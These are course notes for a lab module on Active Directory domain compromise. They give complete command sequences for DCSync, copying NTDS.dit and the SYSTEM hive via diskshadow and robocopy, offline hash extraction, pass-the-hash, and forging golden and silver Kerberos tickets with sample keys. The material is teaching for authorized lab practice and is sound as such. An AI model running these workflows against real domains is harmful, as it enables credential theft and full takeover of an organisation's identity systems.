---
id: M09-STUDENT-NOTES
title: M09 Student Notes
type: student-notes
status: validated
version: "1.0.0"
owner: TCOD
audience: [student]
export: include
last_reviewed: 2026-09-22
tags: [active-directory, domain-compromise, kerberos, credential-material]
module: M09
reviewers:
  - technical-reviewer
  - instructional-reviewer
approved_by: TCOD
release_date: 2026-09-22
---

# M09 — AD Domain Compromise

## What This Module Is For

M09 shows what changes when compromise moves from one account or one workstation to the identity control plane of the domain. You will compare DCSync, `NTDS.dit` exposure, and backup-mediated access through the M08 `ehrmantraut` handoff. You will then connect domain credential material to golden and silver ticket concepts, perform controlled validation, and prepare a clean handoff to M10.

> [!danger] Authorized LAB-03 only
> Run M09 workflows only inside your assigned isolated LAB-03 environment, against the hosts, accounts, services, and workflows authorized by the instructor. Stop immediately if a target, address, account, file, or output appears outside the assigned course lab.

## Starting Point

The normal M09 starting point is:

```text
M08 evidence and credential-material context
+ `ehrmantraut` effective on `hermanos-dc` as Backup Operators and Remote Management Users
+ instructor-confirmed LAB-03 scope
```

Create your M09 evidence folders:

```bash
mkdir -p ~/labs/play-ground/m09/{dcsync,ntds,backup-operators,tickets,validation,notes,screenshots}
```

Do not paste raw hashes, keys, tickets, complete credential dumps, or reusable authentication material into general notes. Record where approved outputs are stored, what they prove, and how sensitive values were handled.

## The M09 Decision Model

> [!abstract] Domain-compromise model
> 1. Identify the domain credential material path.
> 2. Decide whether it is a replication path, database-at-rest path, or backup-mediated exposure path.
> 3. Determine what identity-control-plane risk the result proves.
> 4. Use only the approved ticket-forgery or validation workflow.
> 5. Capture minimum sufficient evidence.
> 6. Stop at the M09 boundary.

```mermaid
flowchart TD
    A[Domain Compromise] --> B[Credential Material]

    B --> C1[DCSync]
    B --> C2[NTDS.dit]
    B --> C3[Backup Operators]

    C1 --> D[Identity Forgery]
    C2 --> D
    C3 --> D

    D --> E1[Golden Ticket]
    D --> E2[Silver Ticket]

    E1 --> F[Controlled Validation]
    E2 --> F

    F --> G[Evidence & Transition to M10]
```

## M09 Is Not M10 or M11

M09 proves and interprets domain-compromise impact. It does not continue into persistence, pivoting, AD CS compromise, broad lateral movement, recovery, or unrestricted post-exploitation.

> [!warning] Boundary rule
> When the approved proof succeeds, stop and document. Do not enumerate unrelated systems, modify additional accounts, establish persistence, pivot, or continue into M10/M11 tasks unless the instructor explicitly starts that module.

## 1. Credential Material

Domain compromise begins with access to credential material that represents the authority of the domain itself. At this stage, you are no longer testing one user password or one local administrator relationship. You are evaluating techniques that can expose domain-wide secrets, privileged account material, Kerberos signing keys, or data that can be used to impersonate high-value identities.

This section introduces three LAB-03 credential-material paths:

- DCSync;
- direct `NTDS.dit` exposure; and
- backup-mediated access through the M08 `ehrmantraut` handoff.

These paths are technically different, but they create a similar operational concern: once domain credential material is exposed, the operator may no longer need the original password, interactive logon, or normal administrative workflow to prove domain-level control.

### Tier 0 risk

Think in terms of Tier 0. Domain controllers, KRBTGT, replication rights, Domain Admins and equivalent privileged groups, Backup Operators effective over domain-controller material, and service or machine accounts that own sensitive SPNs are part of the domain control plane.

> [!important]
> Domain compromise is not the end of the business problem. It is the point where the impact becomes enterprise-scale and the evidence standard becomes more important.

## 2. DCSync

DCSync abuses Active Directory replication behavior. Instead of copying the database file, the operator uses an account with replication-capable rights to request domain credential material from a domain controller.

The key concept is the `DS-Replication-Get-Changes-All` extended right. Domain controllers use replication to keep domain data synchronized. If an account has the relevant rights, it may request secret replication data.

### Impacket DCSync

Running the approved tool path writes output files with the instructor-defined prefix. The `-just-dc` concept tells the tool to obtain domain credential material from the domain controller path.

```text
impacket-secretsdump -outputfile ~/M09/lospollos_hashes -just-dc LOSPOLLOS/superlab_svc:"MYpassword123#"@10.10.10.10
```

You may hear about related options such as `-just-dc-ntlm`, `-just-dc-user <USERNAME>`, `-pwd-last-set`, `-history`, and `-user-status`. In M09, use only the options authorized by the instructor. The learning objective is not to collect the largest dump. It is to prove and interpret the domain-level result safely.

#### Listing hashes, Kerberos keys, and cleartext categories

```text
ls

lospollos_hashes.ntds  lospollos_hashes.ntds.cleartext  lospollos_hashes.ntds.kerberos
```

Record:

- source identity;
- target domain controller;
- output-file reference;
- result category;
- sensitive handling decision; and
- interpretation.

Do not paste broad raw output into your notes.

### Performing the attack with Mimikatz

Mimikatz DCSync is instructor demonstration/reference only in M09.

```powershell
PS C:\> .\mimikatz.exe

mimikatz # privilege::debug

mimikatz # lsadump::dcsync /domain:lospollos.local /user:lospollos\administrator
```

You should be able to explain that the Impacket and Mimikatz examples exercise the same broad concept: using replication-capable rights to obtain domain credential material.

> [!tip]
> Use this short distinction in your notes: DCSync is a replication path.

## 3. `NTDS.dit`

`NTDS.dit` is the Active Directory database stored on a domain controller. For M09, you do not need to understand the internal database format in depth. The important point is that it contains domain identity information and credential-related material for domain users, computers, and service accounts.

This path is different from DCSync. DCSync asks the domain controller for replication data. `NTDS.dit` exposure is a database-at-rest path: the operator obtains access to the domain database, or to a copy of it, and then processes that material offline.

> [!important]
> DCSync and `NTDS.dit` exposure may produce similar-looking credential output, but they are not the same technique. DCSync asks for replication data. `NTDS.dit` exposure targets the database or a copy of the database.

### What the database represents

Active Directory is the control plane for the Windows domain. It stores users, groups, computers, service accounts, policy relationships, and directory objects. The `NTDS.dit` database is one of the core files behind that directory service on a domain controller.

From an attacker’s perspective, the database matters because it can expose password-derived material for many identities. From a defender’s perspective, this means the database and its supporting artifacts must be treated as highly sensitive.

> [!warning]
> Do not think of `NTDS.dit` as “just a file.” In a domain environment, exposure of this database can become exposure of the domain’s identity layer.

### Why supporting artifacts matter

The database alone is not always enough to produce useful credential output. Offline extraction normally requires additional supporting material from the domain controller, such as system-protected data used to interpret or decrypt stored secrets.

For M09, the operational concept is:

```text
NTDS.dit exposure requires the domain database plus the supporting material needed to process it.
```

### How this differs from DCSync

| DCSync | `NTDS.dit` exposure |
|---|---|
| Uses replication behavior | Targets the database or database copy |
| Requires replication rights or equivalent privilege | Requires access to DC storage, protected artifacts, backup material, or copied database material |
| Requests credential material through a protocol path | Processes database material offline |
| Teaches why replication permissions are Tier 0 | Teaches why DC data and backups are Tier 0 |
| Often looks like remote credential dumping | Often looks like database acquisition plus offline parsing |

Both paths can lead to domain credential exposure, but the route is different. That distinction matters because different organizations protect replication rights, domain controllers, backups, and administrative accounts in different ways.

### What you should observe

A strong M09 observation explains:

- what source context was used;
- which domain controller or artifact was involved;
- whether the path was live DC access, copied database material, or backup-related exposure;
- what type of credential material was recovered or proven recoverable;
- why the result represents domain-level risk; and
- how this differs from DCSync.

### Common misconceptions

> [!warning]
> DCSync and `NTDS.dit` exposure are not interchangeable labels. They may support similar downstream outcomes, but they exercise different weaknesses.

> [!warning]
> Domain Admin is not the only lesson. Any path that exposes the domain database, required supporting artifacts, or trusted backup copies can become domain-compromise relevant.

### Boundary for M09

M09 uses `NTDS.dit` exposure to prove domain-compromise impact and prepare for Kerberos ticket-forgery concepts. It does not turn this into broad post-exploitation. Do not pivot, enumerate unrelated systems, establish persistence, or attempt additional actions outside the approved LAB-03 sequence.

## 4. Backup Operators

The Backup Operators path is a specific example of `NTDS.dit` exposure through backup-related privilege. It belongs under the `NTDS.dit` topic rather than as a separate credential-material category.

In LAB-03, the `ehrmantraut` account is the tracked handoff from M08. M09 uses that outcome to show why backup-related rights can become dangerous in an Active Directory environment.

Backup Operators is not identical to Domain Admin. The distinction matters. Domain Admin represents broad administrative control. Backup-related privilege is narrower, but it can still expose material with domain-wide impact if it can access `NTDS.dit` and supporting artifacts.

### Using Backup Operators membership inside LAB-03

Checking privileges showed `SeBackupPrivilege` and `SeRestorePrivilege`. These rights allow protected system files to be read if used correctly.

```text
nxc ldap 10.10.10.10 -d lospollos.local -u w.white -p 'Password1' \
  --query "(sAMAccountName=ehrmantraut)" \
  "cn,sAMAccountName,distinguishedName"

nxc ldap 10.10.10.10 -d lospollos.local -u w.white -p 'Password1' \
  --query "(&(objectClass=group)(member=CN=ehrmantraut,CN=Users,DC=lospollos,DC=local))" \
  "cn,distinguishedName"
```

There are multiple methods to conduct this kind of exposure in controlled environments, including:

- diskshadow and robocopy;
- diskshadow and Dynamic Link Libraries;
- wbadmin utility.

M09 uses the first approach: diskshadow and robocopy. Use the prepared template supplied by the instructor. Do not improvise a new script.

High-level flow:

1. Use diskshadow to create and expose a shadow copy.
2. Robocopy `C:\Windows\NTDS\NTDS.dit` and the SYSTEM registry hive from the snapshot to an instructor-approved location.
3. Transfer those files to the attack host using only the instructor-approved method.
4. Process the material locally through the approved workflow.

### Extracting `NTDS.dit` — diskshadow and robocopy

Prepare the script and upload it to the authorized Windows host as directed.

```bash
nano exploit.dsh

unix2dos exploit.dsh
```
Script content:
```powershell
set verbose on
set metadata c:\\programdata\\meta.cab
set context clientaccessible
set context persistent
begin backup
add volume c: alias cddrive
create
expose %cddrive% z:
end backup
```

The script concept normally includes verbose output, metadata file location, a client-accessible persistent context, a backup block, a C: drive alias, a shadow-copy creation action, an exposed drive letter such as `Z:`, and an end-backup step.

Create the shadow copy with diskshadow:

```text
evil-winrm -i 10.10.10.10 -u ehrmantraut -p 'Password1@'

*Evil-WinRM* PS C:\Users\ehrmantraut\Documents>cd c:\programdata

*Evil-WinRM* PS C:\programdata> upload exploit.dsh

*Evil-WinRM* PS C:\programdata> diskshadow /s c:\\programdata\\exploit.dsh
```

`NTDS.dit` contains the domain database, but the stored secrets are not useful by themselves. The SYSTEM hive contains supporting material needed to process protected credential data from `NTDS.dit`; without matching supporting material, the database may be copied but the credential material cannot be reliably extracted.

Extract `NTDS.dit` and the SYSTEM hive to the approved staging location:

```text
robocopy /b Z:\Windows\ntds . ntds.dit

Evil-WinRM* PS C:\programdata> reg save HKLM\SYSTEM C:\\programdata\\SYSTEM

Evil-WinRM* PS C:\programdata> dir
ntds.dit
SYSTEM
```

Transfer the approved files to your attack host:

```text
Evil-WinRM* PS C:\programdata> download ntds.dit
Evil-WinRM* PS C:\programdata> download system
```

## 5. Domain hash exposure and takeover implications

With `NTDS.dit` and SYSTEM on the attack host, use the approved local extraction workflow:

```
impacket-secretsdump -ntds ntds.dit -system system LOCAL
```

After extracting approved output, validate only what the instructor authorizes:

```text
nxc smb 10.10.10.10 -d lospollos.local -u g.fring -H b131e5513600c31d670d59b99b4dbce0
```

The expected conclusion is not simply “the command worked.” The expected conclusion is that backup-related access can become a domain-compromise path when it exposes domain-controller credential material.

Record:

- account context;
- group membership that enabled the path;
- domain controller or backup artifact involved;
- evidence location;
- output category;
- sensitive-handling decision; and
- interpretation.

> [!warning]
> Backup-related rights can look less dramatic than Domain Admin membership, but they may still affect Tier 0 assets. In M09, the business risk is exposure of domain credential material, not the title of the group.

### Other `NTDS.dit` exposure paths

Backup Operators is only one way `NTDS.dit`-style exposure can happen. M09 demonstrates the approved LAB-03 path, but the broader risk category includes any route that exposes the domain database, required supporting artifacts, or trusted copies of those materials.

| Exposure path | Why it matters |
|---|---|
| Direct domain controller access | A highly privileged user or process on a DC may access domain database material or create an extractable copy. |
| Volume Shadow Copy exposure | Shadow copies can contain protected system files at a point in time. |
| System State backup exposure | Domain controller System State backups may contain AD database material and supporting files. |
| Backup repository compromise | Central backup systems may store copies of DC data. |
| Hypervisor or virtual disk access | VM disks, snapshots, or hypervisor backups can expose underlying DC data. |
| Storage snapshot exposure | SAN, NAS, or cloud-backed snapshots may preserve sensitive DC data outside the live OS. |
| Misplaced copied artifacts | Copied database files, hives, exports, or troubleshooting bundles may be left on shares or staging systems. |
| Decommissioned or cloned DCs | Old images, lab clones, retired disks, or restore points may still contain useful historical material. |
| Backup agent or service compromise | A backup account, agent, or platform with DC backup access can become an indirect exposure path. |

> [!important]
> The practical M09 workflow does not demonstrate every exposure path. The purpose of this section is awareness: `NTDS.dit` risk is not limited to one tool or one command.

## 6. Identity Forgery

Once credential material has been exposed, the next question is what that material allows an operator to prove. In Active Directory, some secrets are valuable because they support Kerberos authentication. If those secrets are compromised, an attacker may be able to create tickets that appear valid to selected services or, in the most serious case, to the domain itself.

M09 introduces golden and silver tickets as proof-of-impact techniques. They are not magic access. A forged ticket depends on the right key material, domain or service context, validation target, and scope.

### Golden ticket

A golden ticket is a forged Kerberos Ticket Granting Ticket, or TGT. In normal Kerberos authentication, a user requests a TGT from the Key Distribution Center. If the request is valid, the domain controller returns a TGT that can later be used to request service tickets for domain resources.

The critical detail is that domain TGTs are protected with key material associated with the `krbtgt` account. If the `krbtgt` material is compromised, an attacker may be able to create forged TGTs that the domain treats as valid.

> [!danger]
> A golden ticket is not just another password-reuse technique. It abuses the domain’s Kerberos trust model. If `krbtgt` material is compromised, the attacker may be able to forge authentication material for highly privileged identities.

At M09 depth, you need four input categories:

- domain name;
- domain SID;
- username to impersonate;
- `krbtgt` hash or key material approved by the instructor.

#### Performing the attack from Linux

First, collect the required domain parameters.

##### 1. Enumerate the domain SID

```bash
impacket-lookupsid lospollos.local/w.white:Password1@hermanos-dc.lospollos.local -domain-sids
```

Example output:

```text
Domain SID is: S-1-5-21-2146669661-3929778639-2536249391
```

This provides the domain SID and user/RID context useful for choosing the impersonation identity.

##### 2. Obtain the KRBTGT AES key

From your DCSync or NTDS output, identify the approved AES256 key category for `krbtgt`.

```text
krbtgt:aes256-cts-hmac-sha1-96:9ad9c539ee5868efdf5753b90ecbb15cd5c402b517a1db6bbe3f53ed9a96ebee
```

> [!note]
> Modern Active Directory environments often prefer or enforce AES. Using only NT hash material may cause ticket rejection in hardened or configured environments.

##### 3. Forge the golden ticket

```bash
impacket-ticketer \
  -aesKey 9ad9c539ee5868efdf5753b90ecbb15cd5c402b517a1db6bbe3f53ed9a96ebee \
  -domain-sid S-1-5-21-2146669661-3929778639-2536249391 \
  -domain lospollos.local \
  -user-id 500 \
  -groups 512 \
  Administrator
```

Breakdown:
- `impacket-ticketer` — Tool used to forge Kerberos tickets
- `-aesKey <key>` — krbtgt AES256 key (preferred over NT hash)
- `-domain-sid <SID>` — Domain SID
- `-domain lospollos.local` — Target domain
- `-user-id 500` — RID for Administrator
- `-groups 512` — Domain Admins group
- `Administrator` — User to impersonate


This generates a Kerberos ticket file:

```text
Administrator.ccache
```

##### 4. Load the ticket

```text
export KRB5CCNAME=Administrator.ccache
```

Optional validation:

```text
klist
```

##### 5. Execute the approved Kerberos validation

```text
impacket-psexec -k -no-pass -dc-ip 10.10.10.10 hermanos-dc.lospollos.local
```

Key flags:
- `-k` — Use Kerberos authentication
- `-no-pass` — Do not prompt for password (uses ticket)
- `-dc-ip` — Explicit domain controller (improves reliability)

Operational notes:

- Time synchronization is critical:

    ```bash
    sudo ntpdate -u hermanos-dc.lospollos.local
    ```

- Prefer AES material when available and required by the environment.
- `KDC_ERR_TGT_REVOKED` can indicate stale KRBTGT material, rejected legacy encryption, or invalid ticket parameters.

### Performing the attack from Windows

M09 does not require student Windows execution for golden tickets. The instructor may mention that Windows tooling such as Rubeus, Mimikatz, and PowerView can support similar concepts. This is reference-only unless the instructor explicitly announces an optional demonstration.

### Detection awareness

Golden tickets may be difficult to distinguish from legitimate Kerberos tickets because they are designed to appear valid to the domain. Unusual ticket lifetimes, unexpected domain fields, or other Kerberos anomalies may be indicators. M09 includes this only as short operator awareness; it is not a recovery or incident-response module.

## 7. Silver Ticket

A silver ticket is narrower than a golden ticket. A golden ticket forges a TGT using KRBTGT material. A silver ticket forges a service ticket for a specific service using the key material of the account that owns the target SPN.

In M09, the service context is CIFS/SMB on `hermanos-dc`, but the exact SPN remains controlled by the instructor.

Required input categories:

- domain name;
- domain SID;
- username to impersonate;
- service-account or machine-account key material;
- machine name that hosts the service;
- SPN that belongs to the service.

### Performing the attack from Linux

From the golden ticket stage, you already have the domain SID. The instructor will identify the approved service context and according values.

#### 1. Required inputs

Domain SID:

```text
S-1-5-21-2146669661-3929778639-2536249391
```

Machine account AES256 key:

```text
HERMANOS-DC$:aes256-cts-hmac-sha1-96:214fb078e5e70a15999d3bb0292a6793f204b3b710ec7e027bc0cc060b99451a
```

Target SPN:

```text
cifs/hermanos-dc.lospollos.local
```

`cifs` stands for Common Internet File System, the SMB file-sharing and remote-administration service context. Tools that use SMB require the correct CIFS service ticket for the target service.

> [!warning]
> The key must belong to the account that owns the SPN. For SMB on a host, this is typically the machine account for that host.

#### 2. Forge the silver ticket

```text
impacket-ticketer \
  -aesKey 214fb078e5e70a15999d3bb0292a6793f204b3b710ec7e027bc0cc060b99451a \
  -domain-sid S-1-5-21-2146669661-3929778639-2536249391 \
  -domain lospollos.local \
  -spn cifs/hermanos-dc.lospollos.local \
  -user-id 500 \
  -groups 512 \
  Administrator
```

Breakdown:
- `impacket-ticketer`  
    Tool used to forge Kerberos tickets (including Silver Tickets).
- `-aesKey <key>`  
    AES256 key of the **machine account (`HERMANOS-DC$`)**, used to sign the ticket.
- `-domain-sid <Domain SID>`  
    Ensures correct domain identity mapping.
- `-domain lospollos.local`  
    Kerberos realm.
- `-spn cifs/hermanos-dc.lospollos.local`  
    Target service (SMB).  
    Ticket is valid **only for this SPN**.
- `-user-id 500`  
    RID of Administrator.
- `-groups 512`  
    Embeds Domain Admin privileges.
- `Administrator`  
    User being impersonated.

#### 3. Load the ticket

```text
export KRB5CCNAME=Administrator.ccache
```

Optional validation:

```text
klist
```

#### 4. Execute via SMB where authorized

```text
impacket-psexec -k -no-pass -dc-ip 10.10.10.10 hermanos-dc.lospollos.local
```

### Key notes

- Service-account alignment is mandatory.
- The ticket is valid only for:

    ```text
    cifs/hermanos-dc.lospollos.local
    ```

- The KDC is not contacted for the forged service ticket workflow itself.
- AES material is the reliable standard where the environment requires it.

### Performing the attack from Windows

Windows tooling such as Rubeus, Mimikatz, and PowerView is reference-only in M09. Student execution is not required.

### Detection awareness

Silver tickets are more limited than golden tickets because their scope is tied to a specific service on a specific host. They may produce different logging patterns because the service ticket is presented directly to the service. M09 includes this only as short operator awareness.

## 8. Golden versus Silver Ticket

| Question | Golden ticket | Silver ticket |
|---|---|---|
| What is forged? | TGT | TGS/service ticket |
| Key material | KRBTGT | Service or machine account that owns the SPN |
| Scope | Domain-wide authentication trust | Specific service/host context |
| Validation | Prove domain trust compromise | Prove service-specific abuse |
| M09 role | Required core practical | Required demonstration; optional expansion |
| Main failure mode | Wrong domain SID, stale KRBTGT material, time skew, rejected encryption | SPN/key mismatch, wrong service, wrong host, time/cache issue |

## 9. Controlled Impact Validation

Controlled impact validation proves that the domain-compromise condition has practical meaning without expanding the exercise beyond LAB-03 scope.

Default proof action:

```text
Kerberos-authenticated SMB/CIFS validation against hermanos-dc using the approved identity/ticket context.
```

A good validation action answers one question: “Did this credential material, ticket, or privilege path give us the access we expected?”

### Validation objective

Before you run the validation step, write one sentence:

```text
I am validating that <TECHNIQUE> provides <EXPECTED ACCESS OR IDENTITY CONTEXT> against <APPROVED TARGET>.
```

### Approved proof actions

Use only the proof action named by the instructor. For normal M09 delivery, this is bounded SMB/CIFS validation against `hermanos-dc`. Remote command validation is allowed only if the instructor explicitly authorizes the workflow.

### Evidence standard

Record:

- timestamp;
- source host;
- identity context;
- target host and service;
- technique;
- command/output reference;
- result;
- interpretation; and
- stop boundary.

### Stop boundary

> [!danger]
> A successful validation is the stopping point. Do not continue into additional enumeration, account changes, persistence, pivoting, unrelated data access, or M10/M11 content.

## 10. Evidence and Transition to M10

M09 ends by consolidating evidence and comparing compromise paths. Your evidence package is not a dump of secrets. It is a controlled record of technique, context, result, and interpretation.

Use this summary format:

| Field | Student note |
|---|---|
| Technique |  |
| Source context |  |
| Target context |  |
| Identity context |  |
| Credential material category |  |
| Output reference |  |
| Sensitive handling |  |
| Result |  |
| Interpretation |  |
| Stop boundary |  |
| M10 handoff note |  |

M10 continues Active Directory attack-path thinking. M09 proves domain-compromise impact and explains implications. M10 introduces additional AD attack paths that do not belong in the main M09 chain. M11 remains reserved for pivoting, session continuity, cleanup, restoration, and post-exploitation operating depth.

## Troubleshooting

| Symptom | Likely interpretation |
|---|---|
| DCSync denied | Current identity does not have required replication-capable rights, or the target/context is wrong. |
| DCSync output missing expected files | Output path, flags, target, or rights may not match the approved workflow. |
| `NTDS.dit` copied but extraction fails | Supporting material may be missing or not matched to the database. |
| Backup path fails | `ehrmantraut` state, WinRM context, diskshadow template use, path, or file-lock behavior may be wrong. |
| Ticket rejected | Check time, domain SID, key material, ticket cache, encryption type, and target service. |
| Silver ticket fails | The key may not belong to the account that owns the SPN. |
| Validation works and more access appears possible | Stop. Record the result and wait for the next module. |

## Self-Check

> [!question]- What is the difference between DCSync and `NTDS.dit` exposure?
> DCSync is a replication path. `NTDS.dit` exposure is a database-at-rest path involving the domain database or a copy plus supporting material.

> [!question]- Why does the Backup Operators path matter?
> Backup-related rights can expose domain-controller material. If that material includes the domain database and supporting artifacts, the result can become domain-compromise relevant.

> [!question]- What does a golden ticket prove?
> It can prove compromise of the domain Kerberos trust boundary when KRBTGT material is available and the forged TGT is accepted in the approved validation context.

> [!question]- What does a silver ticket prove?
> It can prove service-specific authentication abuse when the key material aligns with the service account or machine account that owns the SPN.

> [!question]- What should you do after validation succeeds?
> Capture minimum sufficient evidence, write the interpretation, and stop.

## Readiness Criteria

> [!success] M09 ready
> You are ready for M10 when you can explain each domain-compromise path, identify what it proves, handle sensitive outputs safely, complete the controlled validation record, and describe what M10 may use without carrying raw secrets forward.
